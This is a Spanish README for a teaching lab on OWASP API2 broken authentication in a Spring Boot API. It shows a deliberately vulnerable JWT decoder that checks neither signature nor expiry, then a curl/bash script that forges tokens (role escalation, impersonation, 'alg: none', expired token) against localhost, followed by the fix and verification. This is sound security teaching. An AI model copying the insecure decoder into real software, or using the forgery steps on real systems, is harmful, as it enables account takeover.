# Caso 2. API2:2023 Broken Authentication

| | |
|---|---|
| **Riesgo** | [API2:2023 Broken Authentication](https://api-security.owasp.org/editions/2023/en/0xa2-broken-authentication) |
| **Fallo** | El decodificador de JWT lee los claims del token **sin comprobar la firma ni la caducidad**. |
| **Corrección** | Volver a `NimbusJwtDecoder` con la clave HS256, que valida la firma y la caducidad antes de leer los claims. |
| **Ejemplos** | [`vulnerable/`](vulnerable/) y [`corregido/`](corregido/) |
| **Colección de Postman** | [`postman/api2-autenticacion-rota.postman_collection.json`](postman/api2-autenticacion-rota.postman_collection.json) |
| **Evidencias** | [`evidencias/`](evidencias/) |

Contenido: [1. Contexto](#1-contexto) · [2. Código vulnerable](#2-código-vulnerable) · [3. Explotación](#3-explotación) · [4. Análisis](#4-análisis) · [5. Corrección](#5-corrección) · [6. Verificación](#6-verificación) · [7. Recomendaciones adicionales](#7-recomendaciones-adicionales) · [Referencias](#referencias)

## 1. Contexto

### El riesgo

Una API sufre una **autenticación rota** cuando sus mecanismos para identificar al usuario están mal implementados, y un atacante puede hacerse pasar por otro usuario o saltarse la autenticación. OWASP incluye en este riesgo, entre otros, no comprobar la autenticidad de los tokens, aceptar JWT sin firma (`"alg": "none"`) o con una firma débil y no comprobar su fecha de caducidad.

Es fácil de explotar y de detectar, y su impacto es grave: quien controla la identidad controla todo lo demás. Todas las comprobaciones de autorización de la API, tanto las reglas por rol como la comprobación del propietario de un pedido, se basan en el usuario y el rol que dice el token. Si el token no se valida, esas comprobaciones dejan de proteger.

### El escenario en la API de pedidos

En el login, la API emite un JWT firmado con HS256 que contiene el usuario (`sub`), su rol (`rol`) y la caducidad (`exp`, 30 minutos). En cada petición, Spring Security pasa el token al `JwtDecoder` configurado en `JwtConfig`. Con los claims que devuelve, Spring Security decide quién es el usuario y qué puede hacer.

Un JWT tiene tres partes en Base64URL separadas por puntos: `cabecera.carga.firma`. La carga **no está cifrada**: cualquiera que tenga el token puede leerla y modificarla. Lo único que impide modificarla es la firma, que solo puede generar quien conoce la clave. Por eso, si el servidor no comprueba la firma, el contenido del token lo decide el cliente.

La atacante es **ana** (usuario A, rol USER), que tiene un token legítimo, y la víctima es **bruno** (usuario B), propietario del pedido 4 (`PENDIENTE`).

## 2. Código vulnerable

`vulnerable/src/main/java/es/aitorgc/tfm/pedidos/config/JwtConfig.java`:

```java
@Bean
public JwtDecoder jwtDecoder() {
    // API2 VULNERABLE: el token solo se decodifica, sin comprobar la firma ni la caducidad.
    return token -> {
        try {
            JWT jwt = JWTParser.parse(token);
            Map<String, Object> claims = new HashMap<>(jwt.getJWTClaimsSet().getClaims());
            // Las fechas (iat, exp) llegan como Date; Spring Security las espera como Instant
            claims.replaceAll((nombre, valor) -> valor instanceof Date fecha ? fecha.toInstant() : valor);
            return Jwt.withTokenValue(token)
                    .headers(cabecera -> cabecera.putAll(jwt.getHeader().toJSONObject()))
                    .claims(datos -> datos.putAll(claims))
                    .build();
        } catch (ParseException e) {
            // Solo se rechaza lo que ni siquiera tiene formato de JWT
            throw new BadJwtException("El token no tiene formato JWT", e);
        }
    };
}
```

`JWTParser.parse` solo separa las tres partes y decodifica el Base64: no comprueba la firma, ni el algoritmo, ni la caducidad. Es el mismo error de muchos filtros JWT escritos a mano, que decodifican la carga y se fían de su contenido. El resto de la aplicación es igual que la base: las reglas de `SecurityConfig` y la comprobación del propietario en `PedidoService` siguen ahí, pero trabajan con un usuario y un rol que decide el cliente.

## 3. Explotación

### Arranque del ejemplo vulnerable

```bash
cd api2-autenticacion-rota/vulnerable
docker compose up --build
```

Las dos versiones del caso usan el puerto 8080 y el mismo nombre de proyecto de Docker Compose (`api2-autenticacion-rota`), así que se ejecutan de una en una. Para empezar siempre desde los datos iniciales, para la versión que esté en marcha con `docker compose down` antes de arrancar la otra.

### Ficha de prueba

**Situación de partida**

- Ejemplo recién arrancado (o después de `docker compose down`), con los datos iniciales.
- Usuario A: `ana` / `ana12345`, rol USER.
- Usuario B: `bruno` / `bruno12345`, rol USER, propietario del pedido 4 (`PENDIENTE`).
- ana no conoce la clave de firma de los tokens.

**Pasos y resultado esperado en la versión vulnerable**

| Paso | Acción | Petición | Token | Resultado esperado (vulnerable) |
|---|---|---|---|---|
| 1 | Iniciar sesión como A | `POST /api/auth/login` | — | 200 con un token |
| 2 | Iniciar sesión como B | `POST /api/auth/login` | — | 200 con un token |
| 3 | A consulta su perfil | `GET /api/usuarios/me` | de ana | 200 con el perfil de ana |
| 4 | A intenta listar los usuarios | `GET /api/admin/usuarios` | de ana | 403: con su token auténtico, A no es administradora |
| 5 | A se da el rol ADMIN | `GET /api/admin/usuarios` | de ana con `"rol": "ADMIN"`, sin volver a firmar | **200 con la lista de todos los usuarios** |
| 6 | A se hace pasar por B | `GET /api/usuarios/me` | de ana con `"sub": "bruno"`, sin volver a firmar | **200 con el perfil de bruno** |
| 7 | A consulta el pedido de B | `GET /api/pedidos/4` | el del paso 6 | **200 con el pedido de bruno** |
| 8 | A cancela el pedido de B | `POST /api/pedidos/4/cancelacion` | el del paso 6 | **200, el pedido de bruno queda cancelado** |
| 9 | A usa un token caducado | `GET /api/pedidos` | de ana, bien firmado pero caducado | **200 con los pedidos de ana** |
| 10 | A usa un token sin firma | `GET /api/admin/usuarios` | `"alg": "none"`, rol ADMIN y sin firma | **200 con la lista de todos los usuarios** |
| 11 | B revisa su pedido | `GET /api/pedidos/4` | de bruno | 200 con **`"estado": "CANCELADO"`**, aunque bruno no lo ha cancelado |

Los pasos 5 a 10 demuestran el fallo, y el paso 11, su impacto. Los pasos 3 y 4 son el uso legítimo, que funciona igual en las dos versiones.

El token caducado del paso 9 está firmado correctamente con la clave ficticia del entorno local (`JWT_SECRETO` de `docker-compose.yml`) y caducó el 30/11/2025 a las 23:30 (UTC). Representa un token antiguo que se ha filtrado, por ejemplo en un log, en el historial del navegador o en una captura de pantalla.

**Con Postman.** Importa la colección del caso, escribe en la variable de colección `version` la versión que vas a probar (`vulnerable` o `corregido`) y ejecuta las carpetas en orden: la pestaña *Test Results* de cada petición indica si el código es el esperado. El login de ana guarda su token y, a partir de él, fabrica los tokens manipulados de los pasos 5 a 8 y 10 (pestaña *Scripts* de la petición). El mismo script guarda también el token caducado del paso 9, que va escrito en él: como valor inicial de una variable, Postman puede dejarlo vacío al importar la colección. El nombre de cada petición indica el código esperado en cada versión, por ejemplo «ana se da el rol ADMIN en el token (vulnerable: 200 · corregido: 401)».

Para manipular el token a mano, puedes pegarlo en un decodificador de JWT o, con Burp Suite, usar la extensión *JWT Editor*, que permite cambiar los claims de la petición interceptada sin volver a firmarla. Para que Postman pase por Burp, configura Burp como proxy de Postman (por defecto, `127.0.0.1:8080` en Burp, que choca con la API: cambia el puerto del proxy de Burp, por ejemplo, a `8081`).

**Con `curl`** (en Linux o Git Bash; `base64 -w0` es la versión de GNU).

```bash
login() {
  curl -s -X POST http://localhost:8080/api/auth/login -H 'Content-Type: application/json' \
    -d "{\"username\":\"$1\",\"password\":\"$2\"}" | sed 's/.*"token":"\([^"]*\)".*/\1/'
}
TOKEN_ANA=$(login ana ana12345)           # paso 1
TOKEN_BRUNO=$(login bruno bruno12345)     # paso 2

# Un JWT son tres partes en Base64URL separadas por puntos: cabecera.carga.firma
b64url_a_json() { local s=$(printf '%s' "$1" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; }
json_a_b64url() { base64 -w0 | tr '+/' '-_' | tr -d '='; }
# Cambia la carga del token con una expresión de sed y conserva la firma original
manipular() {
  IFS=. read -r cabecera carga firma <<< "$1"
  echo "$cabecera.$(b64url_a_json "$carga" | sed "$2" | json_a_b64url).$firma"
}

# La carga del token de ana se lee sin ninguna clave: {"sub":"ana","exp":...,"iat":...,"rol":"USER"}
b64url_a_json "$(echo "$TOKEN_ANA" | cut -d. -f2)"; echo

TOKEN_ADMIN=$(manipular "$TOKEN_ANA" 's/"rol":"USER"/"rol":"ADMIN"/')
TOKEN_FALSO_BRUNO=$(manipular "$TOKEN_ANA" 's/"sub":"ana"/"sub":"bruno"/')
TOKEN_CADUCADO='eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhbmEiLCJyb2wiOiJVU0VSIiwiaWF0IjoxNzY0NTQzNjAwLCJleHAiOjE3NjQ1NDU0MDB9.2KLsHC8HC5eYR72DrVI1ZngVkGPEA3Q2XuyASupCUBk'
TOKEN_SIN_FIRMA="$(printf '{"alg":"none"}' | json_a_b64url).$(echo "$TOKEN_ADMIN" | cut -d. -f2)."

# Paso 5: ana se da el rol ADMIN y lista todos los usuarios
curl -s -i http://localhost:8080/api/admin/usuarios -H "Authorization: Bearer $TOKEN_ADMIN"

# Pasos 6 y 8: ana se hace pasar por bruno, ve su perfil y cancela su pedido
curl -s -i http://localhost:8080/api/usuarios/me -H "Authorization: Bearer $TOKEN_FALSO_BRUNO"
curl -s -i -X POST http://localhost:8080/api/pedidos/4/cancelacion -H "Authorization: Bearer $TOKEN_FALSO_BRUNO"

# Pasos 9 y 10: token caducado y token sin firma
curl -s -i http://localhost:8080/api/pedidos -H "Authorization: Bearer $TOKEN_CADUCADO"
curl -s -i http://localhost:8080/api/admin/usuarios -H "Authorization: Bearer $TOKEN_SIN_FIRMA"

# Paso 11: bruno revisa su pedido
curl -s http://localhost:8080/api/pedidos/4 -H "Authorization: Bearer $TOKEN_BRUNO"
```

## 4. Análisis

**Por qué se produce.** Un JWT solo es fiable si se comprueban tres cosas antes de usar su contenido:

- **La firma**: que la haya generado quien conoce la clave, es decir, el servidor en el login.
- **El algoritmo**: que sea el esperado (HS256). Si se acepta el que dice la propia cabecera, el atacante puede elegir `"none"` y no firmar.
- **La caducidad** (`exp`): que el token siga siendo válido.

La versión vulnerable no comprueba ninguna. Decodificar el token no es validarlo: la carga es Base64, no un dato protegido. El fallo no se ve en el uso normal, porque los tokens que emite el login son válidos: para descubrirlo hay que enviar un token manipulado.

**Impacto.**

- **Suplantación de cualquier usuario**: cambiando el `sub`, ana actúa como bruno (pasos 6 a 8). La comprobación del propietario del caso API1 funciona, pero protege al usuario equivocado: el servicio cree que la petición es de bruno.
- **Escalada de privilegios**: cambiando el `rol`, o con un token sin firma, ana usa las funciones de administración (pasos 5 y 10). Las reglas de `SecurityConfig` son correctas, pero se aplican a un rol falso.
- **Los tokens no caducan**: un token filtrado sirve para siempre (paso 9). Cerrar la sesión o esperar 30 minutos no protege a la víctima.
- **Rastro engañoso**: en la versión vulnerable, las peticiones del ataque responden 200 y no dejan ningún aviso. Si algo quedara registrado, aparecería a nombre de bruno o como una acción legítima de un administrador.

## 5. Corrección

`corregido/src/main/java/es/aitorgc/tfm/pedidos/config/JwtConfig.java`:

```java
/**
 * Valida los tokens recibidos: comprueba la firma con HS256 y, por defecto, también la caducidad ({@code exp}).
 * Un token sin firma, con otro algoritmo o caducado se rechaza con 401.
 */
@Bean
public JwtDecoder jwtDecoder() {
    // API2 CORREGIDO: NimbusJwtDecoder comprueba la firma con la misma clave que firma los tokens del login
    // (solo admite HS256) y, después, la caducidad. Si algo falla, el token se rechaza antes de leer sus claims.
    return NimbusJwtDecoder.withSecretKey(clave).macAlgorithm(MacAlgorithm.HS256).build();
}
```

La diferencia completa entre las dos versiones es este fichero (el decodificador y sus `import`):

```bash
diff -ru api2-autenticacion-rota/vulnerable api2-autenticacion-rota/corregido
```

### Por qué así

- **No se escribe código de validación propio.** `NimbusJwtDecoder` es el decodificador de Spring Security: comprueba la firma, rechaza los algoritmos no configurados (incluido `none`) y valida la caducidad con un margen de 60 segundos. Programar estas comprobaciones a mano es repetir un código delicado que ya está probado.
- **El algoritmo lo fija el servidor, no el token.** `macAlgorithm(MacAlgorithm.HS256)` hace que solo se acepten tokens HS256 firmados con la clave. Lo que diga la cabecera del token no cambia cómo se valida.
- **La misma clave firma y valida.** `JwtConfig` crea una sola `SecretKey` a partir de `JWT_SECRETO` y la usa en el codificador del login y en el decodificador.
- **Si el token no es válido, no se usa nada de él.** La validación va antes de leer los claims: un token manipulado no llega a convertirse en un usuario autenticado y la petición termina en 401.

### Qué aporta Spring Security y qué programa el desarrollador

| Control | Quién | En este caso |
|---|---|---|
| **Validar el JWT: firma, algoritmo y caducidad** | **Spring Security** (`NimbusJwtDecoder`), con la clave y el algoritmo que configura el desarrollador | Es lo que falta en la versión vulnerable, que sustituye el decodificador por uno propio, y lo que recupera la corregida. Spring Security valida bien los tokens, pero solo si se usa su decodificador. |
| Elegir, generar y proteger la clave de firma | Desarrollador | `JWT_SECRETO` llega por variable de entorno y `JwtProperties` exige al menos 32 caracteres (256 bits). Igual en las dos versiones. |
| Emitir tokens con caducidad | Desarrollador, con el `JwtEncoder` de Spring Security | `AuthService` pone `exp` a 30 minutos (`app.jwt.caducidad`). Igual en las dos versiones, pero en la vulnerable nadie lo comprueba. |
| Obtener el usuario y el rol del token | Spring Security, con el conversor que configura el desarrollador | `sub` es el usuario y el claim `rol` se convierte en `ROLE_<rol>`. Igual en las dos versiones: el problema no está aquí, sino en que el token no se ha validado antes. |
| Responder 401 y registrar los tokens rechazados | Desarrollador | El gestor de errores de la base devuelve 401 con el formato común y registra cada rechazo como `WARN`, con el motivo y sin el token. |

## 6. Verificación

Para la versión vulnerable con `docker compose down` y arranca la corregida:

```bash
cd api2-autenticacion-rota/corregido
docker compose up --build
```

Repite los mismos pasos de la ficha (la colección de Postman y los comandos `curl` del apartado 3 sirven sin cambios).

**Resultado esperado en la versión corregida**

| Paso | Petición | Token | Resultado esperado (corregido) |
|---|---|---|---|
| 1-2 | `POST /api/auth/login` | — | 200 con un token |
| 3 | `GET /api/usuarios/me` | de ana | 200 con el perfil de ana (**funcionalidad legítima**) |
| 4 | `GET /api/admin/usuarios` | de ana | 403 (**funcionalidad legítima**: las reglas por rol se siguen aplicando) |
| 5 | `GET /api/admin/usuarios` | rol ADMIN sin volver a firmar | **401 «Se necesita un token de acceso válido»** |
| 6 | `GET /api/usuarios/me` | sub bruno sin volver a firmar | **401** |
| 7 | `GET /api/pedidos/4` | sub bruno sin volver a firmar | **401** |
| 8 | `POST /api/pedidos/4/cancelacion` | sub bruno sin volver a firmar | **401** |
| 9 | `GET /api/pedidos` | caducado | **401** |
| 10 | `GET /api/admin/usuarios` | sin firma (`"alg": "none"`) | **401** |
| 11 | `GET /api/pedidos/4` | de bruno | 200 con **`"estado": "PENDIENTE"`**: el intento del paso 8 no ha modificado el pedido |

Los seis 401 tienen la misma respuesta, sin ningún dato:

```json
{"detail":"Se necesita un token de acceso válido","status":401,"title":"Unauthorized"}
```

**Registro en el log.** Cada token rechazado queda registrado con el motivo (`docker compose logs app`). El token nunca se escribe en el log:

```
WARN ... Petición sin autenticar o con token no válido: peticion=GET /api/admin/usuarios motivo="An error occurred while attempting to decode the Jwt: Signed JWT rejected: Invalid signature"
WARN ... Petición sin autenticar o con token no válido: peticion=GET /api/pedidos motivo="An error occurred while attempting to decode the Jwt: Jwt expired at 2025-11-30T23:30:00Z"
WARN ... Petición sin autenticar o con token no válido: peticion=GET /api/admin/usuarios motivo="Unsupported algorithm of none"
```

Los pasos 5 a 8 dejan un aviso de firma no válida cada uno, el 9 uno de token caducado y el 10 uno de algoritmo no admitido. En las dos versiones aparece además el 403 del paso 4 (`Acceso denegado: usuario=ana`). En la versión vulnerable, en cambio, los pasos 5 a 10 responden 200 y no dejan ningún aviso.

**Criterio de corrección.** El caso se da por corregido si se cumplen las tres condiciones:

1. La explotación deja de tener éxito: pasos 5 a 10.
2. La respuesta no revela información protegida: el cuerpo del 401 no contiene datos de ningún usuario ni pedido, y no indica qué ha fallado en el token (el motivo solo queda en el log).
3. La funcionalidad legítima se mantiene: pasos 3, 4 y 11. Además, la versión corregida pasa la colección de la aplicación base (`postman/pedidos-base.postman_collection.json`).

El paso 11 comprueba además el estado de los datos: no basta con que el paso 8 responda 401, el pedido de bruno tiene que seguir `PENDIENTE`.

Los resultados obtenidos en cada ejecución (fecha, versión, respuesta de cada paso y capturas) se registran en [`evidencias/`](evidencias/).

## 7. Recomendaciones adicionales

### Buenas prácticas

- **No escribas tu propio validador de JWT.** Usa el de tu framework (en Spring Security, `NimbusJwtDecoder` o la configuración `spring.security.oauth2.resourceserver.jwt.*`). Si ves código que separa el token por los puntos o decodifica la carga para leer el usuario, revísalo.
- **Fija el algoritmo en el servidor** y no aceptes nunca `"none"`. Con claves asimétricas (RS256), valida con la clave pública del emisor.
- **Protege la clave de firma.** En este repositorio es ficticia y está en `docker-compose.yml` para que los ejemplos funcionen sin configuración. En un entorno real debe ser larga y aleatoria, guardarse en un gestor de secretos y no aparecer nunca en el código ni en el repositorio. Con la clave, cualquiera puede firmar tokens válidos (lo muestra el caso API8).
- **Usa caducidades cortas** y, si hacen falta sesiones largas, *refresh tokens* que se puedan revocar.
- **Comprueba el emisor y el destinatario** (`iss` y `aud`) cuando el token lo emite un servidor de autorización externo.
- **Prueba la API con tokens manipulados**: cambia un claim sin volver a firmar, quita la firma y usa un token caducado. Todos deben dar 401.

### Cobertura de las recomendaciones de OWASP

Recomendaciones del apartado *How To Prevent* de API2:2023 y su cobertura en este caso, junto con la aplicación base:

| Recomendación de OWASP | ¿Cubierta? | Dónde |
|---|---|---|
| Conocer todos los flujos que permiten autenticarse en la API (web, móvil, enlaces de acceso directo...). | Sí | Solo hay un flujo: `POST /api/auth/login` emite el token y todas las demás rutas lo exigen, con denegación por defecto en `SecurityConfig`. |
| Entender cómo funcionan los mecanismos de autenticación que se usan (OAuth no es autenticación, y las claves de API tampoco). | Sí | Es el centro del caso: el apartado 4 explica qué hay que comprobar en un JWT y por qué decodificarlo no es validarlo. |
| No reinventar la rueda en la autenticación, la generación de tokens o el almacenamiento de contraseñas: usar los estándares. | Sí | La corrección sustituye el decodificador escrito a mano por `NimbusJwtDecoder`. La base usa `JwtEncoder` para emitir los tokens y BCrypt para las contraseñas. |
| Tratar los endpoints de recuperación de credenciales como el login (fuerza bruta, limitación y bloqueo). | No aplica | La API no tiene recuperación de contraseña. |
| Pedir de nuevo la autenticación en las operaciones sensibles, como cambiar el email del propietario de la cuenta. | No | `PUT /api/usuarios/me` cambia el email sin pedir la contraseña. Se ha mantenido así para no complicar la aplicación base. En una API real, cambiar el email o la contraseña debería exigir la contraseña actual. |
| Seguir la *Authentication Cheat Sheet* de OWASP. | Parcialmente | La base aplica varias de sus recomendaciones (contraseñas con BCrypt, mismo mensaje para usuario inexistente y contraseña incorrecta, bloqueo tras varios fallos), pero no todas (por ejemplo, la autenticación multifactor). |
| Implementar la autenticación multifactor cuando sea posible. | No | Queda fuera del alcance de la guía. |
| Aplicar en los endpoints de autenticación medidas contra la fuerza bruta más estrictas que la limitación general de peticiones. | Parcialmente | El login bloquea un usuario 15 minutos tras 5 fallos seguidos (`LimitadorIntentosLogin`). No hay límite por dirección IP, así que no frena el *credential stuffing* repartido entre muchos usuarios. |
| Bloquear la cuenta o pedir un captcha para frenar la fuerza bruta contra un usuario concreto, y rechazar las contraseñas débiles. | Parcialmente | Hay bloqueo temporal de la cuenta. No hay comprobación de contraseñas débiles, porque la API no permite registrarse ni cambiar la contraseña (los usuarios son los de los datos iniciales). |
| No usar claves de API para autenticar a los usuarios, sino solo a las aplicaciones cliente. | Sí | La API no usa claves de API: los usuarios se autentican con usuario y contraseña, y después con el JWT. |

## Referencias

- [OWASP API Security Top 10 (2023): API2 Broken Authentication](https://api-security.owasp.org/editions/2023/en/0xa2-broken-authentication)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP JSON Web Token for Java Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [RFC 8725: JSON Web Token Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725)
- [Spring Security: OAuth 2.0 Resource Server JWT](https://docs.spring.io/spring-security/reference/servlet/oauth2/resource-server/jwt.html)
- [CWE-347: Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html)
- [CWE-613: Insufficient Session Expiration](https://cwe.mitre.org/data/definitions/613.html)
